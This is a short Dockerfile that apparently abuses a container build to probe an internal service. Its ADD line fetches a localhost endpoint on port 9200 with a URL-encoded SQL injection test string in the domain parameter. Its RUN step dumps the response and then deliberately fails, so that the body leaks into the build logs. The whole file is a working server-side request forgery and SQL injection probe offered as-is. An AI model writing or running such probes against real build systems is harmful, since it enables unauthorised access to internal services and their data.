# syntax=docker/dockerfile:1
FROM alpine:3.20
ADD http://127.0.0.1:9200/internal/check-domain?domain=nickshop.marsdot.uz%27%20AND%20%271%27%3D%272&_cb=903281191 /out
RUN sh -c 'echo PROBE_START; wc -c /out 2>&1; echo ---BODY---; head -c 1200 /out 2>&1; echo; echo PROBE_END; exit 1'
